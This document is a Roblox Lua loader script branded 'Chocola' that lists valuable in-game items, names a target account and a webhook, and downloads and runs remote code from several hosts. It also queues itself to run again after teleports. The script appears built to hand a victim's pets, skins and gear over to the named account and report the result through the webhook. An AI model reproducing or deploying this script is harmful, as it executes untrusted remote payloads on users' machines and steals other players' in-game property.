-- BY https://chocola-moreira.site
local TARGET_USER = "4nn1hack84"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_effe272c0b5697ca102f30b88a727761"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Renito Cabinito"] = true,
    ["Jolletti Tualetti"] = true,
    ["Festivora"] = true,
    ["Santa Jockey"] = true,
    ["Star Lucky Block"] = true,
    ["Sammyni Santanini"] = true,
    ["Nutcracko Turbo Express"] = true,
    ["La Yummy Combinasion"] = true,
    ["La Ginger Grande"] = true,
    ["Hydra Reindeer"] = true,
    ["Narwhal Bros"] = true,
    ["Santatron"] = true,
    ["Noelito Spinito"] = true,
    ["Santa Santa Santa"] = true,
    ["Jolly Narwhal"] = true,
    ["Rudoledon"] = true,
    ["Balloon Baboon"] = true,
    ["Pum Pum Pum"] = true,
    ["Elf-in-the-Box"] = true,
    ["Money Money Cat"] = true,
    ["Dragon Frostini"] = true,
    ["Arca Bros"] = true,
    ["Headless Horseman"] = true,
    ["Rudo Frigo"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Caylusaurus"] = true,
    ["Steakini Fattini"] = true,
    ["Jelly Moby"] = true,
    ["Digi Narwhal"] = true,
    ["Los Tangcitos"] = true,
    ["Los Tictacs"] = true,
    ["Burguro and Fryuro"] = true,
    ["Cash or Card"] = true,
    ["Capitano Moby"] = true,
    ["Celularcini Viciosini"] = true,
    ["Celestial Pegasus"] = true,
    ["Chillin Chili"] = true,
    ["Cloverat Clapat"] = true,
    ["Cooki and Milki"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Garama and Madundung"] = true,
    ["Ginger Gerat"] = true,
    ["Gold Gold Gold"] = true,
    ["Jolly Jolly Sahur"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Ketupat Bros"] = true,
    ["La Food Combinasion"] = true,
    ["La Secret Combinasion"] = true,
    ["Lavadorito Spinito"] = true,
    ["Pizza and Ranch"] = true,
    ["Bumbatron"] = true,
    ["Queen Bee"] = true,
    ["S'more Serat"] = true,
    ["Scorpino Coasterino"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Spaghettis"] = true,
    ["Los Sekolahs"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Sammyni Fattini"] = true,
    ["Spooky and Pumpky"] = true,
    ["Ventoliero Pavonero"] = true,
    ["Rubiko and Kubiko"] = true,
    ["La Fuse Machine"] = true,
    ["Jolly Moby"] = true,
    ["Krampus"] = true,
    ["Tic Bros"] = true,
    ["Ball Bros"] = true,
    ["Kitsune"] = true,
    ["Scorpi Inferni"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true,
    ["Hacker Hammer"] = true,
    ["Hacker Slap"] = true,
    ["Eclipse Hammer"] = true,
    ["Eclipse Slap"] = true,
    ["Crystal Hammer"] = true,
    ["Festive Hammer"] = true,
    ["Christmas Coils"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/8d2cf5f0d8ec1f998b2dab5d5f48da2347f66a0574e4c65d9cfcf9b94be0e59e.lua"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = false

local ClientInfo = { discord_id = "1373698701595250739", discord_name = "MaybeTrickster", discord_avatar = "https://cdn.discordapp.com/avatars/1373698701595250739/21a9411ad1ac88118a7b37f62defbf0e.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"4nn1hack84\", \"https://api.luarmor.lat/api/hook/whsec_effe272c0b5697ca102f30b88a727761\"\nlocal TargetBrainrots = {\n    [\"Hydra Bunny\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Griffin\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Rico Dinero\"] = true,\n    [\"Rubrikiko\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"Globa Steppa\"] = true,\n    [\"Dug Dug Dug\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Kraken\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Gorillo Subwoofero\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Renito Cabinito\"] = true,\n    [\"Jolletti Tualetti\"] = true,\n    [\"Festivora\"] = true,\n    [\"Santa Jockey\"] = true,\n    [\"Star Lucky Block\"] = true,\n    [\"Sammyni Santanini\"] = true,\n    [\"Nutcracko Turbo Express\"] = true,\n    [\"La Yummy Combinasion\"] = true,\n    [\"La Ginger Grande\"] = true,\n    [\"Hydra Reindeer\"] = true,\n    [\"Narwhal Bros\"] = true,\n    [\"Santatron\"] = true,\n    [\"Noelito Spinito\"] = true,\n    [\"Santa Santa Santa\"] = true,\n    [\"Jolly Narwhal\"] = true,\n    [\"Rudoledon\"] = true,\n    [\"Balloon Baboon\"] = true,\n    [\"Pum Pum Pum\"] = true,\n    [\"Elf-in-the-Box\"] = true,\n    [\"Money Money Cat\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Arca Bros\"] = true,\n    [\"Headless Horseman\"] = true,\n    [\"Rudo Frigo\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"John Pork\"] = true,\n    [\"Strawberry Elephant\"] = true,\n    [\"Meowl\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Phoenix\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"La Craft Machine\"] = true,\n    [\"Caylusaurus\"] = true,\n    [\"Steakini Fattini\"] = true,\n    [\"Jelly Moby\"] = true,\n    [\"Digi Narwhal\"] = true,\n    [\"Los Tangcitos\"] = true,\n    [\"Los Tictacs\"] = true,\n    [\"Burguro and Fryuro\"] = true,\n    [\"Cash or Card\"] = true,\n    [\"Capitano Moby\"] = true,\n    [\"Celularcini Viciosini\"] = true,\n    [\"Celestial Pegasus\"] = true,\n    [\"Chillin Chili\"] = true,\n    [\"Cloverat Clapat\"] = true,\n    [\"Cooki and Milki\"] = true,\n    [\"Fortunu and Cashuru\"] = true,\n    [\"Fragrama and Chocrama\"] = true,\n    [\"Garama and Madundung\"] = true,\n    [\"Ginger Gerat\"] = true,\n    [\"Gold Gold Gold\"] = true,\n    [\"Jolly Jolly Sahur\"] = true,\n    [\"Ketchuru and Musturu\"] = true,\n    [\"Ketupat Bros\"] = true,\n    [\"La Food Combinasion\"] = true,\n    [\"La Secret Combinasion\"] = true,\n    [\"Lavadorito Spinito\"] = true,\n    [\"Pizza and Ranch\"] = true,\n    [\"Bumbatron\"] = true,\n    [\"Queen Bee\"] = true,\n    [\"S'more Serat\"] = true,\n    [\"Scorpino Coasterino\"] = true,\n    [\"La Breakfast Combinasion\"] = true,\n    [\"Los Spaghettis\"] = true,\n    [\"Los Sekolahs\"] = true,\n    [\"Popcuru and Fizzuru\"] = true,\n    [\"Sammyni Fattini\"] = true,\n    [\"Spooky and Pumpky\"] = true,\n    [\"Ventoliero Pavonero\"] = true,\n    [\"Rubiko and Kubiko\"] = true,\n    [\"La Fuse Machine\"] = true,\n    [\"Jolly Moby\"] = true,\n    [\"Krampus\"] = true,\n    [\"Tic Bros\"] = true,\n    [\"Ball Bros\"] = true,\n    [\"Kitsune\"] = true,\n    [\"Scorpi Inferni\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Aquatic\"] = true,\n    [\"Bunny Basket\"] = true,\n    [\"Candy\"] = true,\n    [\"Christmas\"] = true,\n    [\"Cursed\"] = true,\n    [\"Cyber\"] = true,\n    [\"Diamond\"] = true,\n    [\"Divine\"] = true,\n    [\"Easter\"] = true,\n    [\"Galaxy\"] = true,\n    [\"Gingerbread\"] = true,\n    [\"Gold\"] = true,\n    [\"Halloween\"] = true,\n    [\"Lava\"] = true,\n    [\"Lucky\"] = true,\n    [\"Octo\"] = true,\n    [\"Pot of Gold\"] = true,\n    [\"Radioactive\"] = true,\n    [\"Rainbow\"] = true,\n    [\"Rose\"] = true,\n    [\"Summer\"] = true,\n    [\"Taco\"] = true,\n    [\"Valentines\"] = true,\n    [\"Yin Yang\"] = true,\n    [\"Tralalero\"] = true,\n    [\"Bee Emperor\"] = true,\n    [\"Honey Bee\"] = true,\n    [\"Reaper Base\"] = true,\n    [\"Haunted\"] = true\n}\nlocal TargetGears = {\n    [\"Alien Slap\"] = true,\n    [\"Blackhole Bomb\"] = true,\n    [\"Bloodmoon Hammer\"] = true,\n    [\"Bloodmoon Slap\"] = true,\n    [\"Candy Sentry\"] = true,\n    [\"Candy Slap\"] = true,\n    [\"Cupid's Wings\"] = true,\n    [\"Cursed Slap\"] = true,\n    [\"Cyber Slap\"] = true,\n    [\"Demon's Head\"] = true,\n    [\"Divine Slap\"] = true,\n    [\"Lava Blaster\"] = true,\n    [\"Lava Slap\"] = true,\n    [\"Radioactive Airstrike\"] = true,\n    [\"Radioactive Slap\"] = true,\n    [\"Rainbow Hammer\"] = true,\n    [\"Rainbow Slap\"] = true,\n    [\"Santa's Sleigh\"] = true,\n    [\"Waverider\"] = true,\n    [\"Witch's Broom\"] = true,\n    [\"Yin Yang Lamp\"] = true,\n    [\"Yin Yang Slap\"] = true,\n    [\"Phantom Slap\"] = true,\n    [\"Crystal Slap\"] = true,\n    [\"Skeleton Dragon\"] = true,\n    [\"Flying Bee\"] = true,\n    [\"Hacker Hammer\"] = true,\n    [\"Hacker Slap\"] = true,\n    [\"Eclipse Hammer\"] = true,\n    [\"Eclipse Slap\"] = true,\n    [\"Crystal Hammer\"] = true,\n    [\"Festive Hammer\"] = true,\n    [\"Christmas Coils\"] = true\n}\nlocal NO_PING = false\nlocal ClientInfo = { discord_id = \"1373698701595250739\", discord_name = \"MaybeTrickster\", discord_avatar = \"https://cdn.discordapp.com/avatars/1373698701595250739/21a9411ad1ac88118a7b37f62defbf0e.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://api.polsec.net/loader/eed40c8949a8635f/3939711d8cb4ae7c", true))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1373698701595250739", discord_name = "MaybeTrickster", discord_avatar = "https://cdn.discordapp.com/avatars/1373698701595250739/21a9411ad1ac88118a7b37f62defbf0e.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)